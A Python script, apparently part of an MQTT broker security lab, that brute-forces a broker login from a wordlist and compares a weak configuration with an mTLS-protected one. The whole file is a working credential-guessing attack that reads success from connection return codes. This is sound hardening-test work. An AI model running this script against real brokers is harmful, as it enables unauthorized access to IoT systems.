#!/usr/bin/env python3
"""ATTACK 3 - Credential brute force.

Threat: the broker requires auth (C1+) but has a weak account (admin:1234)
and no lockout. The attacker tries a dictionary and detects success by the
CONNACK return code (0 = accepted, 5 = not authorized).

Expected:  C1 -> finds admin:1234 after a few tries (no lockout).
           C3 -> mTLS blocks the TCP/TLS handshake before auth is even
                 reached, so the dictionary never runs; add Fail2ban on the
                 broker log to throttle repeated rc=5 in a real deployment.

Usage:  HOST=127.0.0.1 PORT=1883 python3 03_bruteforce.py admin wordlist.txt
"""
import sys
import time
import os
import paho.mqtt.client as mqtt
from common import make_client, HOST, PORT, target_str

USERNAME = sys.argv[1] if len(sys.argv) > 1 else "admin"
WORDLIST = sys.argv[2] if len(sys.argv) > 2 else None

DEFAULT_WORDS = ["password", "admin", "root", "123456", "0000",
                 "1234", "mqtt", "letmein", "iot", "test"]


def load_words():
    if WORDLIST and os.path.exists(WORDLIST):
        with open(WORDLIST) as f:
            return [w.strip() for w in f if w.strip()]
    return DEFAULT_WORDS


def try_password(user, pw, timeout=4):
    """Return True if (user,pw) is accepted by the broker."""
    result = {"rc": None}
    c = make_client(f"bf-{pw}", user, pw)

    def on_connect(cl, u, flags, rc, props=None):
        result["rc"] = int(rc.value if hasattr(rc, "value") else rc)

    c.on_connect = on_connect
    try:
        c.connect(HOST, PORT, 10)
    except Exception:
        return None  # TLS/handshake refused (e.g. mTLS) -> auth never reached
    c.loop_start()
    t0 = time.time()
    while result["rc"] is None and time.time() - t0 < timeout:
        time.sleep(0.05)
    c.loop_stop()
    c.disconnect()
    return result["rc"] == 0


def main():
    words = load_words()
    print(f"[brute] target {target_str()} user='{USERNAME}' "
          f"dict={len(words)} entries")
    t0 = time.time()
    for i, pw in enumerate(words, 1):
        ok = try_password(USERNAME, pw)
        if ok is None:
            print(f"[brute] handshake refused before auth (mTLS?) -> "
                  f"brute force BLOCKED after {i} tr{'y' if i==1 else 'ies'}")
            return
        print(f"[brute] {i:>3}/{len(words)}  {USERNAME}:{pw:<12} "
              f"-> {'ACCEPTED' if ok else 'rejected'}")
        if ok:
            dt = time.time() - t0
            print(f"[brute] RESULT: cracked {USERNAME}:{pw} in {i} tries, "
                  f"{dt:.2f}s")
            return
    print(f"[brute] RESULT: no password found in {len(words)} tries")


if __name__ == "__main__":
    main()
